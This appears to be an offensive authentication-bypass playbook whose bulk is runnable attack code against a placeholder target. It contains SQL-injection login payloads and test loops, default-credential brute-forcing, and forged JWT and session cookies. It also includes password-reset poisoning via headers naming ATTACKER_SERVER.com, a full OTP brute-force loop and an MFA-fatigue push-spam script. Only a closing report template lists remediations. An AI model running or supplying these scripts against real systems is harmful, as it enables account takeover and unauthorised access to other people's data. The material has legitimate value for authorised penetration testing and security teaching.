# Authentication Bypass Techniques

## Overview
Authentication bypass exploits weaknesses in login mechanisms, session management, and
identity verification. This playbook covers SQL injection in login forms, default credential
attacks, JWT manipulation, cookie tampering, password reset token exploitation, OTP bypass,
and MFA fatigue attacks. Each technique includes practical payloads and testing methodology.

## Prerequisites
```bash
# On attacker — Kali Linux
sudo apt-get update && sudo apt-get install -y \
  burpsuite hydra john jwt-tool python3-pip curl jq

pip install pyjwt requests

mkdir -p /workspace/output/TARGET_auth
```

---

## Phase 1: SQL Injection in Login Forms

Bypass authentication by injecting SQL into username/password fields.

```bash
# Classic auth bypass payloads — Username field
admin' --
admin' #
admin'/*
' OR 1=1 --
' OR 1=1 #
' OR '1'='1' --
' OR '1'='1'/*
admin' OR '1'='1
admin') OR ('1'='1
") OR ("1"="1

# Password field injections (when username is validated first)
' OR 1=1 --
anything' OR '1'='1
' OR 'x'='x

# Bypass with UNION (if app checks: SELECT * FROM users WHERE user=X AND pass=Y)
' UNION SELECT 'admin','admin_password_hash',1 --
' UNION SELECT 1,'admin',1 --

# Bypass login and extract data simultaneously
admin' AND 1=2 UNION SELECT 1,CONCAT(username,':',password),3 FROM users LIMIT 1 --

# Test with curl
curl -X POST "http://TARGET/login" \
  -d "username=admin'+OR+'1'%3D'1'--&password=anything" \
  -v 2>&1 | tee /workspace/output/TARGET_auth/sqli_login.txt

# Test multiple payloads from file
cat > /workspace/output/TARGET_auth/sqli_payloads.txt << 'PLEOF'
admin' --
admin' #
' OR 1=1 --
' OR '1'='1' --
admin') OR ('1'='1' --
" OR "1"="1" --
admin' OR 1=1 LIMIT 1 --
PLEOF

while IFS= read -r payload; do
  echo "[*] Testing: $payload"
  RESP=$(curl -s -o /dev/null -w "%{http_code}:%{size_download}" \
    -X POST "http://TARGET/login" \
    -d "username=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$payload'))")&password=x")
  echo "    Response: $RESP"
done < /workspace/output/TARGET_auth/sqli_payloads.txt \
  | tee /workspace/output/TARGET_auth/sqli_results.txt
```

---

## Phase 2: Default Credential Attacks

Test for common default username/password combinations.

```bash
# Automated default credential testing with Hydra
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
  -P /usr/share/seclists/Passwords/Default-Credentials/default-passwords.txt \
  TARGET http-post-form \
  "/login:username=^USER^&password=^PASS^:Invalid credentials" \
  -t 16 -f 2>&1 | tee /workspace/output/TARGET_auth/hydra_defaults.txt

# Common default credentials to test manually
# admin:admin
# admin:password
# admin:123456
# root:root
# root:toor
# administrator:administrator
# test:test
# guest:guest
# user:user
# demo:demo

# Vendor-specific defaults
# Tomcat: tomcat:tomcat, admin:admin, manager:manager
# Jenkins: admin:admin (or no auth)
# Grafana: admin:admin
# phpMyAdmin: root:(empty)
# MongoDB: (no auth by default)
# Redis: (no auth by default)
# Elasticsearch: (no auth by default)

# Test common web admin panels
curl -s -X POST "http://TARGET:8080/manager/html" -u "tomcat:tomcat" -o /dev/null -w "%{http_code}"
curl -s "http://TARGET:9200/" -o /dev/null -w "%{http_code}"
curl -s -X POST "http://TARGET:3000/login" -d '{"user":"admin","password":"admin"}' \
  -H "Content-Type: application/json" -o /dev/null -w "%{http_code}"

# CrackMapExec for network services
crackmapexec smb TARGET -u admin -p admin
crackmapexec ssh TARGET -u root -p root
crackmapexec winrm TARGET -u administrator -p 'P@ssw0rd'
```

---

## Phase 3: JWT Manipulation

Exploit weaknesses in JSON Web Token implementations.

```bash
# Decode JWT (without verification)
echo "eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZ3Vlc3QifQ.SIGNATURE" | cut -d. -f2 | base64 -d 2>/dev/null | jq .

# Attack 1: Algorithm None (CVE-2015-9235)
# Change alg to "none" and remove signature
python3 << 'PYEOF'
import base64, json

header = {"alg": "none", "typ": "JWT"}
payload = {"user": "admin", "role": "administrator"}
h = base64.urlsafe_b64encode(json.dumps(header).encode()).rstrip(b'=').decode()
p = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=').decode()
token = f"{h}.{p}."
print(f"None-alg token: {token}")
with open("/workspace/output/TARGET_auth/jwt_none.txt", "w") as f:
    f.write(token)
PYEOF

# Test none algorithm
curl -s "http://TARGET/api/admin" \
  -H "Authorization: Bearer $(cat /workspace/output/TARGET_auth/jwt_none.txt)" \
  | tee /workspace/output/TARGET_auth/jwt_none_result.txt

# Attack 2: Algorithm Confusion (RS256 → HS256)
# If server uses RS256 but accepts HS256, the public key becomes the HMAC secret
# Get the public key
openssl s_client -connect TARGET:443 < /dev/null 2>/dev/null | openssl x509 -pubkey -noout > /workspace/output/TARGET_auth/pubkey.pem

python3 << 'PYEOF'
import jwt, json

with open("/workspace/output/TARGET_auth/pubkey.pem", "r") as f:
    pubkey = f.read()

payload = {"user": "admin", "role": "administrator"}
token = jwt.encode(payload, pubkey, algorithm="HS256")
print(f"Confused token: {token}")
with open("/workspace/output/TARGET_auth/jwt_confused.txt", "w") as f:
    f.write(token)
PYEOF

# Attack 3: Weak secret brute-force
# Using john
echo "JWT_TOKEN_HERE" > /workspace/output/TARGET_auth/jwt_hash.txt
john /workspace/output/TARGET_auth/jwt_hash.txt \
  --wordlist=/usr/share/wordlists/rockyou.txt \
  --format=HMAC-SHA256

# Using hashcat (mode 16500)
hashcat -m 16500 /workspace/output/TARGET_auth/jwt_hash.txt \
  /usr/share/wordlists/rockyou.txt \
  -o /workspace/output/TARGET_auth/jwt_cracked.txt

# Attack 4: JWT kid header injection
python3 << 'PYEOF'
import jwt

# kid pointing to /dev/null (empty key)
token = jwt.encode(
    {"user": "admin", "role": "admin"},
    key="",
    algorithm="HS256",
    headers={"kid": "/dev/null"}
)
print(f"kid-injected token: {token}")

# kid with SQL injection
token_sqli = jwt.encode(
    {"user": "admin"},
    key="found_key",
    algorithm="HS256",
    headers={"kid": "key1' UNION SELECT 'found_key' -- "}
)
print(f"kid-sqli token: {token_sqli}")
PYEOF
```

---

## Phase 4: Cookie Tampering

Manipulate session cookies to escalate privileges or impersonate users.

```bash
# Inspect cookies
curl -s -v "http://TARGET/login" 2>&1 | grep -i "set-cookie"

# Common cookie-based auth bypasses

# Base64-encoded role in cookie
echo -n '{"user":"guest","role":"user"}' | base64
# Tamper: change role to admin
echo -n '{"user":"guest","role":"admin"}' | base64
# Set the tampered cookie
curl -s "http://TARGET/admin" \
  -H "Cookie: session=eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoiYWRtaW4ifQ==" \
  | tee /workspace/output/TARGET_auth/cookie_tamper.txt

# Predictable session IDs
# Collect multiple session IDs and look for patterns
for i in $(seq 1 20); do
  curl -s -c - "http://TARGET/login" -d "user=test&pass=test" 2>/dev/null \
    | grep session
done | tee /workspace/output/TARGET_auth/session_ids.txt

# Session fixation — set a known session ID before victim authenticates
curl -s "http://TARGET/login" -H "Cookie: PHPSESSID=attacker_controlled_session"

# Insecure deserialization in cookies (PHP)
# If cookie contains serialized PHP object:
# O:4:"User":2:{s:4:"name";s:5:"guest";s:5:"admin";b:0;}
# Tamper to:
# O:4:"User":2:{s:4:"name";s:5:"admin";s:5:"admin";b:1;}

# Flask session cookie decoding (unsigned)
pip install flask-unsign
flask-unsign --decode --cookie "FLASK_SESSION_COOKIE_VALUE"
flask-unsign --sign --cookie "{'user':'admin','is_admin':True}" --secret "secret_key"
flask-unsign --unsign --cookie "COOKIE_VALUE" --wordlist /usr/share/wordlists/rockyou.txt
```

---

## Phase 5: Password Reset Token Exploitation

Abuse weak password reset mechanisms to take over accounts.

```bash
# Predictable reset tokens — collect multiple and analyze
for i in $(seq 1 10); do
  curl -s -X POST "http://TARGET/forgot-password" \
    -d "email=attacker@test.com" -v 2>&1 | grep -i "token\|reset\|link"
done | tee /workspace/output/TARGET_auth/reset_tokens.txt

# Brute-force short tokens (4-6 digit OTPs)
# Generate a wordlist
seq -w 000000 999999 > /workspace/output/TARGET_auth/otp_wordlist.txt

# Brute-force with ffuf
ffuf -w /workspace/output/TARGET_auth/otp_wordlist.txt \
  -u "http://TARGET/reset-password?token=FUZZ&email=victim@target.com" \
  -mc 200,302 -t 50 \
  -o /workspace/output/TARGET_auth/reset_brute.txt

# Host header injection for reset link poisoning
curl -X POST "http://TARGET/forgot-password" \
  -d "email=victim@target.com" \
  -H "Host: ATTACKER_SERVER.com" \
  -v 2>&1 | tee /workspace/output/TARGET_auth/host_header_reset.txt

# X-Forwarded-Host injection
curl -X POST "http://TARGET/forgot-password" \
  -d "email=victim@target.com" \
  -H "X-Forwarded-Host: ATTACKER_SERVER.com" \
  -v

# Referrer leak — if reset page contains external links
# The reset token in the URL may leak via Referer header

# Token reuse — check if tokens are invalidated after use
# Use a token, then try using it again
```

---

## Phase 6: OTP Bypass and MFA Fatigue

Circumvent one-time password and multi-factor authentication controls.

```bash
# OTP bypass — response manipulation
# Intercept the OTP verification response in Burp
# Change {"success":false} to {"success":true}
# Or change HTTP 403 to 200

# OTP bypass — status code manipulation
curl -s -X POST "http://TARGET/verify-otp" \
  -d "otp=000000" -v 2>&1 | tee /workspace/output/TARGET_auth/otp_bypass.txt

# Direct navigation bypass — skip the OTP page entirely
# After entering valid credentials, navigate directly to:
curl -s "http://TARGET/dashboard" \
  -H "Cookie: session=VALID_SESSION_BEFORE_MFA" \
  | tee /workspace/output/TARGET_auth/mfa_skip.txt

# OTP brute-force (if no rate limiting)
for otp in $(seq -w 000000 999999); do
  RESP=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST "http://TARGET/verify-otp" \
    -d "otp=$otp" \
    -H "Cookie: session=COOKIE")
  if [ "$RESP" = "302" ] || [ "$RESP" = "200" ]; then
    echo "[+] Valid OTP: $otp"
    break
  fi
done 2>&1 | tee /workspace/output/TARGET_auth/otp_brute.txt

# OTP reuse — check if OTP can be used multiple times
# Use valid OTP, then try the same OTP again

# MFA fatigue attack (push notification spam)
# Repeatedly trigger MFA push notifications until user approves
# Automate login attempts that trigger push:
for i in $(seq 1 50); do
  curl -s -X POST "http://TARGET/login" \
    -d "username=victim&password=known_password" \
    -o /dev/null
  sleep 10  # space out to avoid lockout but maintain pressure
done

# Backup code exploitation
# If 8-digit backup codes: 10^8 = 100M combinations
# If limited to 10 codes: enumerate common patterns

# SIM swap / SS7 for SMS-based OTP (social engineering, not technical)
# Document the risk without execution
```

---

## Phase 7: Additional Bypass Techniques

```bash
# HTTP verb tampering — access admin endpoints with different methods
curl -X GET "http://TARGET/admin" -v       # blocked
curl -X POST "http://TARGET/admin" -v      # might work
curl -X PUT "http://TARGET/admin" -v
curl -X PATCH "http://TARGET/admin" -v
curl -X OPTIONS "http://TARGET/admin" -v

# HTTP header-based bypass
curl "http://TARGET/admin" -H "X-Original-URL: /admin" -v
curl "http://TARGET/admin" -H "X-Rewrite-URL: /admin" -v
curl "http://TARGET/anything" -H "X-Custom-IP-Authorization: 127.0.0.1" -v
curl "http://TARGET/admin" -H "X-Forwarded-For: 127.0.0.1" -v
curl "http://TARGET/admin" -H "X-Remote-IP: 127.0.0.1" -v
curl "http://TARGET/admin" -H "X-Remote-Addr: 127.0.0.1" -v

# Path traversal bypass
curl "http://TARGET/admin" -v             # 403
curl "http://TARGET//admin" -v            # double slash
curl "http://TARGET/./admin" -v           # dot slash
curl "http://TARGET/admin/" -v            # trailing slash
curl "http://TARGET/admin..;/" -v         # Tomcat bypass
curl "http://TARGET/%2f%61%64%6d%69%6e" -v  # URL encoded
curl "http://TARGET/ADMIN" -v             # case variation

# IDOR — access other users' resources by changing identifiers
curl "http://TARGET/api/user/1/profile" -H "Cookie: session=USER2_SESSION"
curl "http://TARGET/api/user/2/profile" -H "Cookie: session=USER2_SESSION"
# Enumerate user IDs
for id in $(seq 1 100); do
  curl -s "http://TARGET/api/user/$id/profile" \
    -H "Cookie: session=VALID_SESSION" \
    -o /workspace/output/TARGET_auth/idor_$id.json
done
```

---

## Report Template

```bash
cat > /workspace/output/TARGET_auth/report.md << 'RPTEOF'
# Authentication Bypass Assessment — Engagement Report

## Target
- **Application:** http://TARGET
- **Login Endpoint:** /login
- **Date:** $(date -u +"%Y-%m-%d %H:%M UTC")

## Vulnerabilities Found

| # | Technique             | Endpoint          | Impact                    |
|---|-----------------------|-------------------|---------------------------|
| 1 | SQL Injection Login   | /login            | Full auth bypass          |
| 2 | JWT alg:none          | /api/*            | Admin impersonation       |
| 3 | Default Credentials   | /admin            | Grafana admin:admin       |
| 4 | Cookie Role Tampering | /dashboard        | Privilege escalation      |
| 5 | OTP Brute-Force       | /verify-otp       | MFA bypass (no rate limit)|
| 6 | Reset Token Enum      | /forgot-password  | Account takeover          |

## Accounts Compromised
- admin (via SQL injection)
- victim@target.com (via password reset poisoning)

## Recommendations
1. Implement parameterized queries for all authentication logic
2. Change all default credentials; enforce strong password policy
3. Validate JWT algorithms server-side (reject none, enforce RS256)
4. Sign and encrypt session cookies; avoid storing roles client-side
5. Implement rate limiting and account lockout on OTP verification
6. Use cryptographically random, single-use, time-limited reset tokens
7. Deploy MFA with phishing-resistant methods (FIDO2/WebAuthn)
RPTEOF

echo "[+] Report saved to /workspace/output/TARGET_auth/report.md"
```
